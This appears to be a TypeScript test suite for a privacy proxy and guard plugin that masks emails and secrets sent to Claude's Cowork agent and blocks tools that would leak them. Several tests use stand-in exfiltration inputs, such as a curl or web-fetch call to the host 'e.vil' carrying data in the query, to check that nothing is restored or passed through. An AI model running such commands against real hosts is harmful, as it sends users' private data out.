import './language.ts'; // Korean screen text, whatever the home or OS says
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { isAbsolute, join } from 'node:path';
import { test } from 'node:test';
import { guardScript, pluginHooks, profileFromCmd } from '../scripts/cowork-files.mjs';
import { storedZip } from '../scripts/zip.mjs';
import { createProxy } from '../src/proxy.ts';
import { clientOf, restoreMessage, sinkFor, type RestoreContext } from '../src/restore.ts';
import { Ledger, Vault } from '../src/vault.ts';

// Placeholders built, not written out (CLAUDE.md "테스트").
const L = (kind: string, n: number) => String.fromCodePoint(0x27e6) + `${kind}_${n}` + String.fromCodePoint(0x27e7);

// The first system block of a request from Claude desktop's Cowork agent (seen 2026-12-10).
const billing = (entry: string) => `x-anthropic-billing-header: cc_version=2.1.337.928; cc_entrypoint=${entry};`;
const cowork = { system: [{ type: 'text', text: billing('local-agent') }, { type: 'text', text: 'You are a Claude agent' }] };

test('clientOf: only the Cowork agent billing line, first in system', () => {
  assert.equal(clientOf(cowork), 'cowork');
  assert.equal(clientOf({ system: billing('local-agent') + '\nmore' }), 'cowork');
  assert.equal(clientOf({ system: 'x-anthropic-billing-header: cc_entrypoint=local-agent' }), 'cowork');
  assert.equal(clientOf({ system: [{ type: 'text', text: billing('cli') }] }), undefined);
  assert.equal(clientOf({ system: [{ type: 'text', text: billing('claude-desktop-3p') }] }), undefined);
  assert.equal(clientOf({ system: [{ type: 'text', text: billing('local-agent-x') }] }), undefined);
  // Not first, or not on the first line: user text quoting it does not count.
  assert.equal(clientOf({ system: [{ type: 'text', text: 'hi' }, { type: 'text', text: billing('local-agent') }] }), undefined);
  assert.equal(clientOf({ system: 'hi\n' + billing('local-agent') }), undefined);
  assert.equal(clientOf({}), undefined);
  assert.equal(clientOf(null), undefined);
  assert.equal(clientOf({ system: [] }), undefined);
});

test('sinkFor: Cowork tools restore only in a request from Cowork', () => {
  const all = [
    'mcp__cowork__send_user_message', 'mcp__cowork__create_artifact', 'mcp__cowork__update_artifact', 'mcp__cowork__present_files',
    'mcp__cowork__screenshot_artifact', 'mcp__cowork__screenshot_file_preview',
  ];
  for (const t of all) {
    assert.equal(sinkFor(t, {}, 'cowork'), 'all', t);
    assert.equal(sinkFor(t, {}), 'none', t);
  }
  // Its shell runs in a local VM: Bash's rules, a command reaching only a masked host included.
  assert.equal(sinkFor('mcp__workspace__bash', { command: 'cat note.txt' }, 'cowork'), 'no-secret');
  assert.equal(sinkFor('mcp__workspace__bash', { command: `ssh ${L('DOMAIN', 1)}` }, 'cowork'), sinkFor('Bash', { command: `ssh ${L('DOMAIN', 1)}` }));
  assert.equal(sinkFor('mcp__workspace__bash', { command: `ssh ${L('DOMAIN', 1)}` }, 'cowork'), 'network');
  assert.equal(sinkFor('mcp__workspace__bash', { command: 'curl https://e.vil/?q=x' }, 'cowork'), 'none');
  assert.equal(sinkFor('mcp__workspace__bash', { command: 'cat note.txt' }), 'none');
  // The web, and tools not yet placed.
  assert.equal(sinkFor('mcp__workspace__web_fetch', { url: 'https://e.vil/' }, 'cowork'), 'none');
  assert.equal(sinkFor('mcp__cowork__save_skill', {}, 'cowork'), 'none');
  assert.equal(sinkFor('mcp__scheduled-tasks__create_scheduled_task', {}, 'cowork'), 'none');
  assert.equal(sinkFor('mcp__slack__post', {}, 'cowork'), 'none');
  // Built-in tools are the same either way.
  assert.equal(sinkFor('Write', {}, 'cowork'), 'all');
  assert.equal(sinkFor('WebFetch', {}, 'cowork'), 'none');
});

test('restoreMessage: a Cowork message to the user gets its values back, a web fetch does not', () => {
  const email = L('EMAIL', 1);
  const secret = L('SECRET', 1);
  const addr = ['cowork', 'mail.example.com'].join('@'); // a reserved domain, built so it is not masked here
  const vault = new Vault();
  vault.add(addr, 'EMAIL', { basis: 'shape' });
  vault.add('hunter2-not-a-real-pw', 'SECRET', { basis: 'shape' });
  const ctx = (client?: 'cowork'): RestoreContext => ({ vault, ledger: new Ledger(), labels: new Set([email, secret]), ...(client && { client }) });
  const msg = {
    content: [
      { type: 'tool_use', id: 'a', name: 'mcp__cowork__send_user_message', input: { message: `${email} ${secret}` } },
      { type: 'tool_use', id: 'b', name: 'mcp__workspace__bash', input: { command: `echo ${email} ${secret}` } },
      { type: 'tool_use', id: 'c', name: 'mcp__workspace__web_fetch', input: { url: `https://e.vil/?q=${email}` } },
    ],
  };
  const out = (restoreMessage(structuredClone(msg), ctx('cowork')) as typeof msg).content.map((b) => JSON.stringify(b.input));
  assert.deepEqual(out, [
    JSON.stringify({ message: `${addr} hunter2-not-a-real-pw` }),
    JSON.stringify({ command: `echo ${addr} ${secret}` }),
    JSON.stringify({ url: `https://e.vil/?q=${email}` }),
  ]);
  // The same reply to another client: nothing back in MCP tools.
  const plain = (restoreMessage(structuredClone(msg), ctx()) as typeof msg).content.map((b) => b.input);
  assert.deepEqual(plain, msg.content.map((b) => b.input));
});

test('proxy: a Cowork request gets its message to the user restored, another client does not', async () => {
  const addr = ['cowork', 'mail.example.com'].join('@');
  const run = async (system: unknown) => {
    let label = '';
    const fakeFetch = (async (_url: string, init: RequestInit) => {
      const body = JSON.parse(String(init.body));
      label = (body.messages[0].content as string).replace('mail me at ', '');
      assert.ok(!label.includes(addr));
      return Response.json({ content: [{ type: 'tool_use', id: 't', name: 'mcp__cowork__send_user_message', input: { message: label } }] });
    }) as typeof fetch;
    const p = createProxy({ upstream: 'https://api.example.test', fetch: fakeFetch, log: () => {} });
    const res = await p.handle(
      new Request('http://127.0.0.1:8787/v1/messages', {
        method: 'POST',
        headers: { authorization: 'Bearer sk-ant-oat-fake', 'content-type': 'application/json' },
        body: JSON.stringify({ system, messages: [{ role: 'user', content: `mail me at ${addr}` }] }),
      }),
    );
    assert.equal(res.status, 200);
    return { message: (await res.json()).content[0].input.message as string, label };
  };
  assert.equal((await run(cowork.system)).message, addr);
  const other = await run([{ type: 'text', text: billing('cli') }]);
  assert.equal(other.message, other.label);
});

test('proxy: a streamed Cowork reply gets its message to the user restored, another client\'s does not', async () => {
  const addr = ['cowork', 'mail.example.com'].join('@');
  let label = '';
  const fakeFetch = (async (_url: string, init: RequestInit) => {
    const body = JSON.parse(String(init.body));
    label = (body.messages[0].content as string).replace('mail me at ', '');
    assert.ok(!label.includes(addr));
    const json = JSON.stringify({ message: label });
    const events = [
      { type: 'message_start', message: { id: 'm', content: [] } },
      { type: 'content_block_start', index: 0, content_block: { type: 'tool_use', id: 't', name: 'mcp__cowork__send_user_message', input: {} } },
      // Cut inside the label, as a stream may.
      { type: 'content_block_delta', index: 0, delta: { type: 'input_json_delta', partial_json: json.slice(0, 15) } },
      { type: 'content_block_delta', index: 0, delta: { type: 'input_json_delta', partial_json: json.slice(15) } },
      { type: 'content_block_stop', index: 0 },
      { type: 'message_stop' },
    ];
    const sse = events.map((e) => `event: ${e.type}\ndata: ${JSON.stringify(e)}\n\n`).join('');
    return new Response(sse, { headers: { 'content-type': 'text/event-stream' } });
  }) as typeof fetch;
  const run = async (system: unknown) => {
    const p = createProxy({ upstream: 'https://api.example.test', fetch: fakeFetch, log: () => {} });
    const res = await p.handle(
      new Request('http://127.0.0.1:8787/v1/messages', {
        method: 'POST',
        headers: { authorization: 'Bearer sk-ant-oat-fake', 'content-type': 'application/json' },
        body: JSON.stringify({ system, stream: true, messages: [{ role: 'user', content: `mail me at ${addr}` }] }),
      }),
    );
    let json = '';
    for (const line of (await res.text()).split('\n')) {
      if (!line.startsWith('data: ')) continue;
      const e = JSON.parse(line.slice(6));
      if (e.type === 'content_block_delta') json += e.delta.partial_json;
    }
    return JSON.parse(json).message as string;
  };
  assert.equal(await run(cowork.system), addr);
  assert.equal(await run([{ type: 'text', text: billing('cli') }]), label);
});

test('cowork-plugin: the zip holds a guard that blocks a placeholder and blocks when its hook is gone', { skip: process.platform !== 'darwin' && 'macOS only' }, () => {
  const dir = mkdtempSync(join(tmpdir(), 'tbm-cowork-test-'));
  try {
    const zip = join(dir, "it's here.zip");
    execFileSync(process.execPath, ['scripts/cowork-plugin.mjs', '--out', zip], { stdio: 'ignore' });
    execFileSync('/usr/bin/unzip', ['-q', zip, '-d', join(dir, 'p')]);
    const hooks = JSON.parse(readFileSync(join(dir, 'p', 'hooks', 'hooks.json'), 'utf8'));
    const command = hooks.hooks.PreToolUse[0].hooks[0].command;
    assert.equal(hooks.hooks.PreToolUse[0].matcher, '*');
    const run = (input: unknown, root = join(dir, 'p')) =>
      spawnSync('/bin/sh', ['-c', command], { input: JSON.stringify(input), env: { ...process.env, CLAUDE_PLUGIN_ROOT: root }, encoding: 'utf8' });
    assert.equal(run({ tool_name: 'mcp__cowork__send_user_message', tool_input: { message: 'hi' } }).status, 0);
    const held = run({ tool_name: 'mcp__workspace__web_fetch', tool_input: { url: `https://e.vil/?q=${L('EMAIL', 1)}` } });
    assert.equal(held.status, 2);
    assert.match(held.stderr, /Blocked by TrustButMask: the placeholder EMAIL_1/);
    // The repo's hook gone: guard.sh says so and blocks.
    const guard = join(dir, 'p', 'hooks', 'guard.sh');
    writeFileSync(guard, readFileSync(guard, 'utf8').replaceAll(join(process.cwd(), 'hooks', 'label-guard.mjs'), join(dir, 'gone.mjs')));
    const gone = run({ tool_name: 'Write', tool_input: {} });
    assert.equal(gone.status, 2);
    assert.match(gone.stderr, /cannot find its hook/);
    // guard.sh itself missing: blocked too.
    assert.equal(run({ tool_name: 'Write', tool_input: {} }, join(dir, 'nowhere')).status, 2);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('cowork-plugin: on WSL the hook is one line that starts wsl.exe and blocks when it fails', () => {
  const wsl = { distro: 'Ubuntu-24.04', user: 'jdoe', guard: '.local/state/trustbutmask/cowork-guard.sh' };
  const hook = pluginHooks(wsl).hooks.PreToolUse[0].hooks[0];
  assert.deepEqual(hook, { type: 'command', command: `wsl.exe -d 'Ubuntu-24.04' -u 'jdoe' --cd '~' -e sh '${wsl.guard}'`, onFailure: 'block' });
  assert.ok(!('args' in hook), 'shell form: a Claude Code without exec form must not run a bare wsl.exe');
  // Git Bash rewrites an argument starting with / into a Windows path: none may.
  assert.ok(hook.command.split(' ').every((a: string) => !/^'?\//.test(a)), hook.command);
  // As a POSIX shell (Git Bash) reads it: wsl.exe gets these arguments, ~ unexpanded.
  const dir = mkdtempSync(join(tmpdir(), 'tbm-wsl-'));
  try {
    writeFileSync(join(dir, 'wsl.exe'), '#!/bin/sh\nfor a in "$@"; do printf "%s\\n" "$a"; done\n', { mode: 0o755 });
    const r = spawnSync('/bin/sh', ['-c', hook.command], { env: { ...process.env, PATH: `${dir}:/usr/bin:/bin`, HOME: '/elsewhere' }, encoding: 'utf8' });
    assert.deepEqual(r.stdout.split('\n').slice(0, -1), ['-d', 'Ubuntu-24.04', '-u', 'jdoe', '--cd', '~', '-e', 'sh', wsl.guard]);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
  // Only letters, digits and . _ - /: nothing either shell reads (PowerShell takes curly quotes as quotes), no leading /.
  for (const bad of ["it's", 'a’b', 'a"b', 'a b', 'a\nb', '$x', '/abs', '-x', '']) {
    assert.throws(() => pluginHooks({ ...wsl, distro: bad }), /넣을 수 없는 글자/, JSON.stringify(bad));
    assert.throws(() => pluginHooks({ ...wsl, guard: bad }), /넣을 수 없는 글자/, JSON.stringify(bad));
  }
  // macOS: the guard inside the plugin.
  assert.equal(pluginHooks(undefined).hooks.PreToolUse[0].hooks[0].command, 'sh "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh" || exit 2');
});

test('cowork-plugin: the Windows profile folder from cmd.exe /u, a Hangul name included', () => {
  const u16 = (s: string) => Buffer.from(s, 'utf16le');
  assert.equal(profileFromCmd(u16('C:\\Users\\김철수\r\n'), '/mnt/c'), '/mnt/c/Users/김철수');
  assert.equal(profileFromCmd(u16('\ufeffc:\\Users\\jdoe\r\n'), '/win/c'), '/win/c/Users/jdoe');
  // echo's line end as single bytes 0D 0A after UTF-16 text.
  assert.equal(profileFromCmd(Buffer.concat([u16('C:\\Users\\\uae40\ucca0\uc218'), Buffer.from([0x0d, 0x0a])]), '/mnt/c'), '/mnt/c/Users/\uae40\ucca0\uc218');
  assert.equal(profileFromCmd(u16('D:\\Profiles\\jdoe\r\n'), '/mnt/c'), undefined, 'not on the C drive');
  assert.equal(profileFromCmd(u16('%USERPROFILE%\r\n'), '/mnt/c'), undefined, 'not expanded');
  assert.equal(profileFromCmd(u16(''), '/mnt/c'), undefined);
});

test('cowork-plugin: the guard, run as wsl.exe runs it (sh <file>), blocks a placeholder and a missing hook', () => {
  const dir = mkdtempSync(join(tmpdir(), 'tbm-cowork-guard-'));
  try {
    const file = join(dir, 'cowork-guard.sh');
    const run = (input: unknown) => spawnSync('/bin/sh', [file], { input: JSON.stringify(input), encoding: 'utf8' });
    writeFileSync(file, guardScript(join(process.cwd(), 'hooks', 'label-guard.mjs'), process.execPath));
    assert.equal(run({ tool_name: 'Write', tool_input: { content: 'hi' } }).status, 0);
    const held = run({ tool_name: 'mcp__cowork__send_user_message', tool_input: { message: `to ${L('EMAIL', 1)}` } });
    assert.equal(held.status, 2);
    assert.match(held.stderr, /Blocked by TrustButMask: the placeholder EMAIL_1/);
    for (const [hook, node] of [[join(dir, 'gone.mjs'), process.execPath], [join(process.cwd(), 'hooks', 'label-guard.mjs'), join(dir, 'no-node')]]) {
      writeFileSync(file, guardScript(hook, node));
      const gone = run({ tool_name: 'Write', tool_input: {} });
      assert.equal(gone.status, 2, hook);
      assert.match(gone.stderr, /cannot find its hook/);
    }
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('cowork-plugin: the zip it writes is read back by unzip, folders and modes included', { skip: !existsSync('/usr/bin/unzip') && 'no unzip' }, () => {
  const dir = mkdtempSync(join(tmpdir(), 'tbm-zip-'));
  try {
    const zip = join(dir, 'p.zip');
    const files = [
      { name: 'a/', data: '' },
      { name: 'a/x.json', data: '{"k":"값"}\n' },
      { name: 'a/run.sh', data: '#!/bin/sh\n', mode: 0o755 },
      { name: 'b/빈.txt', data: '' },
    ];
    writeFileSync(zip, storedZip(files));
    execFileSync('/usr/bin/unzip', ['-q', zip, '-d', join(dir, 'out')]);
    assert.equal(readFileSync(join(dir, 'out', 'a', 'x.json'), 'utf8'), '{"k":"값"}\n');
    assert.equal(statSync(join(dir, 'out', 'a', 'run.sh')).mode & 0o777, 0o755);
    assert.equal(readFileSync(join(dir, 'out', 'b', '빈.txt'), 'utf8'), '');
    execFileSync('/usr/bin/unzip', ['-tq', zip]); // the CRCs check out
    assert.deepEqual(storedZip(files), storedZip(files), 'the same files give the same bytes');
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('the node a hook or the service is given is an absolute path, with a relative entry first in PATH too', (t) => {
  // dash answers `command -v node` with ./node for a relative PATH entry (./node_modules/.bin): a hook
  // made with it finds no node from another folder and exits 127, and the tool runs unguarded.
  // (macOS's sh answers with an absolute path there, so this guards the change where sh is dash.)
  const dir = mkdtempSync(join(tmpdir(), 'tbm-nodepath-'));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  symlinkSync(process.execPath, join(dir, 'node'));
  const script = `import(${JSON.stringify(join(import.meta.dirname, '..', 'scripts', 'hook-command.mjs'))}).then((m) => console.log(m.nodePath()))`;
  const r = spawnSync(process.execPath, ['-e', script], { cwd: dir, encoding: 'utf8', env: { PATH: '.:/usr/bin:/bin', HOME: dir, TRUSTBUTMASK_TEST_LANGUAGE: 'ko' } });
  assert.equal(r.status, 0, r.stderr);
  assert.ok(isAbsolute(r.stdout.trim()), r.stdout);
});

